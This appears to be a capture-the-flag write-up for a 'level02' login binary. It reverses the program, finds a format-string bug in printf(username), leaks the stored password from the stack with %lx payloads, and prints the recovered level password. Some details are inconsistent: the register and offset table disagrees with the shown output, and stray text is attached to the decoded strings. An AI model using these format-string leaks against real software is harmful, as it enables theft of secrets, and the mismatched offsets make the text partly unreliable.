
at first i start runing the level02:

```bash
./level02 
===== [ Secure Access System v1.0 ] =====
/***************************************\
| You must login to access this system. |
\**************************************/
--[ Username:
```

the program require a 'Username' input

i try to enter 'admin'

```bash
--[ Username: admin
--[ Password:
```

then it request 'Password', itry 123

```bash
--[ Username: admin
--[ Password: 123
*****************************************
admin does not have access!
```

"admin does not have access!" , probably i need some password and username !

i disassemble level02 exec:

```bash
echo 'info functions' | gdb level02
(gdb) All defined functions:
Non-debugging symbols:
0x0000000000400640  _init
0x0000000000400670  strncmp
0x0000000000400670  strncmp@plt
0x0000000000400680  puts
0x0000000000400680  puts@plt
0x0000000000400690  fread
0x0000000000400690  fread@plt
0x00000000004006a0  fclose
0x00000000004006a0  fclose@plt
0x00000000004006b0  system
0x00000000004006b0  system@plt
0x00000000004006c0  printf
0x00000000004006c0  printf@plt
0x00000000004006d0  strcspn
0x00000000004006d0  strcspn@plt
0x00000000004006e0  __libc_start_main
0x00000000004006e0  __libc_start_main@plt
0x00000000004006f0  fgets
0x00000000004006f0  fgets@plt
0x0000000000400700  fopen
0x0000000000400700  fopen@plt
0x0000000000400710  exit
0x0000000000400710  exit@plt
0x0000000000400720  fwrite
0x0000000000400720  fwrite@plt
0x0000000000400730  _start
0x000000000040075c  call_gmon_start
0x0000000000400780  __do_global_dtors_aux
0x00000000004007f0  frame_dummy
0x0000000000400814  main
0x0000000000400ac0  __libc_csu_init
0x0000000000400b50  __libc_csu_fini
0x0000000000400b60  __do_global_ctors_aux
0x0000000000400b98  _fini
(gdb) quit
```

this is a main function with a long code :

```bash
echo 'disas main' | gdb -q level02 | wc -l
156
```

after reversing from assem to c code.

i wonder the program read "/home/users/level03/.pass", and stor it at read_bytes var

```c
open_passfile = fopen("/home/users/level03/.pass", "r");
if (open_passfile == NULL) {
    fwrite("ERROR: failed to open password file\n", 1, 36, stderr);
    exit(1);
}

read_bytes = fread(pass_file_content, 1, 41, open_passfile);
pass_file_content[strcspn(pass_file_content, "\n")] = '\0';
fclose(open_passfile);
```

then it ask for 'Username' and 'Password',

```c
puts("===== [ Secure Access System v1.0 ] =====");
puts("/***************************************\\");
puts("| You must login to access this system. |");
puts("\\***************************************/");

printf("--[ Username: ");
fgets(username, 100, stdin);
username[strcspn(username, "\n")] = '\0';

// Prompt for Password
printf("--[ Password: ");
fgets(user_password, 100, stdin);
user_password[strcspn(user_password, "\n")] = '\0';

puts("*****************************************");
```



```c
if (strncmp(pass_file_content, user_password, 41) == 0) {
    printf("Greetings, %s!\n", username);
    system("/bin/sh");
    return 0;
} else {
    printf(username); 
    puts(" does not have access!");
    exit(1);
}
```

So I need to enter the same password stored in "/home/users/level03/.pass" to execute "/bin/sh" and then read "/home/users/level03/.pass".

What a joke.

but if we deep resoning at code we find there is a 

```c
printf(username);
puts(" does not have access!");
```

which is executed when the password input =! Password

as we see the printf function recive format string from user directly

which mean we can see the stack content if we pass "%" on username input, Format String Vulnerability

In a 64-bit Linux architecture (x86-64), the calling convention dictates how printf fetches its arguments:
- The first 6 arguments are passed via CPU registers (RDI, RSI, RDX, RCX, R8, R9).
- Any argument beyond the 6th must be pulled directly off the stack memory.

Because the binary loads the contents of the real flag file (/home/users/level03/.pass) 
into a local buffer on the stack before asking for our input,
that secret string is sitting in memory waiting to be compared.

1 RDI (Holds the format string itself, which is our username buffer pointer)
2 RSI (1st format argument)
3 RDX (2nd format argument)
4 RCX (3rd format argument)
5 R8  (4th format argument)
6 R9  (5th format argument)

we know from assem code that:

1
The program reads the content of the secret password file using the fread function.
The destination buffer where the file contents will be stored must be placed in the first argument register (%rdi).

```asm
0x004008d9 <+193>: lea    -0xa0(%rbp),%rax    ; Loads the address of the buffer into %rax
0x004008e0 <+200>: mov    %rax,%rdi           ; Moves that address into %rdi (1st argument)
0x004008e3 <+203>: callq  0x400710 <fread@plt> ; Calls fread(buffer, 1, 41, open_passfile)
```

2
The program reads the username from standard input using fgets.
The destination buffer for the input string must be passed as the first argument (%rdi).
like :

```asm
0x0040093c <+292>: lea    -0x70(%rbp),%rax    ; Loads the address of the buffer into %rax
0x00400940 <+296>: mov    %rax,%rdi           ; Moves that address into %rdi (1st argument)
0x00400943 <+299>: callq  0x400670 <fgets@plt> ; Calls fgets(buffer, 100, stdin)
```

3.
and it prompts for the password entry immediately after capturing the username.
It invokes fgets to store my password input into a distinct local array.

```asm
0x00400980 <+360>: mov    0x2008d1(%rip),%rax  ; Loads stdin reference
0x00400987 <+367>: mov    %rax,%rdx            ; Moves stdin pointer to %rdx (3rd argument)
0x0040098a <+370>: mov    $0x64,%esi           ; Sets maximum input length to 100 bytes (2nd argument)
0x0040098f <+375>: lea    -0x110(%rbp),%rax    ; Loads the address of the password buffer into %rax
0x00400996 <+382>: mov    %rax,%rdi            ; Moves that address into %rdi (1st argument)
0x00400997 <+383>: callq  0x400670 <fgets@plt>  ; Calls fgets(user_password, 100, stdin)
```

4.
The FILE * reference pointer returned by fopen must be preserved dynamically,
so the application can pass it to subsequent file operations (fread, fclose).

```asm
0x00400872 <+90>:  callq  0x4006e0 <fopen@plt> ; Opens file stream
0x00400877 <+95>:  mov    %rax,-0x8(%rbp)      ; Standard 64-bit return value in %rax is saved to -0x8
```

so:

the parrameters of printf will be listed as :

```txt
POSITION   | LOCATION/REGISTER | DATA CONTENTS / REPRESENTATION
------------|-------------------|--------------------------------------------------------
 %1$        | RDI (CPU Reg)     | Pointer to username buffer ("format string")
 %2$        | RSI (CPU Reg)     | Leftover scratch/garbage data from previous operations
 %3$        | RDX (CPU Reg)     | Leftover scratch/garbage data
 %4$        | RCX (CPU Reg)     | Leftover scratch/garbage data
 %5$        | R8  (CPU Reg)     | Leftover scratch/garbage data
 %6$        | R9  (CPU Reg)     | Leftover scratch/garbage data
============|===================|========================================================
 [STACK MEMORY STARTS HERE - READ VIA RSP POINTER]
------------|-------------------|--------------------------------------------------------
 %7$ (Slot 1)  | RSP + 0x00     | Padding / Compiler alignment space
 %8$ (Slot 2)  | RSP + 0x08     | Padding / Compiler alignment space
 %9$ (Slot 3)  | RSP + 0x10     | Local variable / tracking metric (read_bytes)
 %10$ (Slot 4) | RSP + 0x18     | Pointer tracking flag file stream handle (open_passfile)
 %11$ (Slot 5) | RSP + 0x20     | user_password buffer [Bytes 1-8]
 %12$ (Slot 6) | RSP + 0x28     | user_password buffer [Bytes 9-16]
 %13$ (Slot 7) | RSP + 0x30     | user_password buffer [Bytes 17-24]
 %14$ (Slot 8) | RSP + 0x38     | user_password buffer [Bytes 25-32]
 %15$ (Slot 9) | RSP + 0x40     | user_password buffer [Bytes 33-40]
 %16$ (Slot 10)| RSP + 0x48     | user_password buffer [Bytes 41-48]
 %17$ (Slot 11)| RSP + 0x50     | user_password buffer [Bytes 49-56]
 %18$ (Slot 12)| RSP + 0x58     | user_password buffer [Bytes 57-64]
 %19$ (Slot 13)| RSP + 0x60     | user_password buffer [Bytes 65-72]
 %20$ (Slot 14)| RSP + 0x68     | user_password buffer [Bytes 73-80]
 %21$ (Slot 15)| RSP + 0x70     | user_password buffer [Bytes 81-88]
------------|-------------------|--------------------------------------------------------
 %22$ (Slot 16)| RSP + 0x78     | pass_file_content [Bytes 1-8]   <-- TARGET STARTS HERE!
 %23$ (Slot 17)| RSP + 0x80     | pass_file_content [Bytes 9-16]
 %24$ (Slot 18)| RSP + 0x88     | pass_file_content [Bytes 17-24]
 %25$ (Slot 19)| RSP + 0x90     | pass_file_content [Bytes 25-32]
 %26$ (Slot 20)| RSP + 0x98     | pass_file_content [Bytes 33-40]
------------|-------------------|--------------------------------------------------------
 %27$ (Slot 21)| RSP + 0xa0     | username buffer [Bytes 1-8]     (Where our exploit input strings live)
 %28$ (Slot 22)| RSP + 0xa8     | username buffer [Bytes 9-16]
```

i executed a command to dump several sequential 8-byte chunks (words) from the stack in hexadecimal format (%lx),
using a pipe to feed it cleanly:

to proof everything is ok:

i run this command to check if i realy print my input using prinf

```bash
(echo "ABCDEFGH %27\$lx %28\$lx %29\$lx"; echo "") | ./level02
===== [ Secure Access System v1.0 ] =====
/***************************************\
| You must login to access this system. |
\**************************************/
--[ Username: --[ Password: *****************************************
ABCDEFGH 0 4847464544434241 20786c2437322520 does not have access!
```

which mean "ABCDEFGH" = "4847464544434241" using Little-Endian Reversing

```bash
echo '%22$lx %23$lx %24$lx %25$lx %26$lx' | ./level02
===== [ Secure Access System v1.0 ] =====
/***************************************\
| You must login to access this system. |
\**************************************/
--[ Username: --[ Password: *****************************************
756e505234376848 45414a3561733951 377a7143574e6758 354a35686e475873 48336750664b394d does not have access!
```

Reversing Little-Endian Blocks:
```txt
1: 756e505234376848 - Reversed: 4868373452506e75 - ASCII: Hh74RPnuBlock
2: 45414a3561733951 - Reversed: 51397361354a4145 - ASCII: Q9sa5JAEBlock
3: 377a7143574e6758 - Reversed: 58674e5743717a37 - ASCII: XgNWCqz7Block
4: 354a35686e475873 - Reversed: 7358476e68354a35 - ASCII: sXGnh5J5Block
5: 48336750664b394d - Reversed: 4d394b6650673348 - ASCII: M9KfPg3H

By stringing the decoded ASCII segments together in their proper sequence, we reconstructed the exact 40-character password token:

```txt
Hh74RPnuQ9sa5JAEXgNWCqz7sXGnh5J5M9KfPg3H
```

so by testing:

```bash
./level02 
===== [ Secure Access System v1.0 ] =====
/***************************************\
| You must login to access this system. |
\**************************************/
--[ Username: admin
--[ Password: Hh74RPnuQ9sa5JAEXgNWCqz7sXGnh5J5M9KfPg3H
*****************************************
Greetings, admin!
$ cat /home/users/level03/.pass
Hh74RPnuQ9sa5JAEXgNWCqz7sXGnh5J5M9KfPg3H
```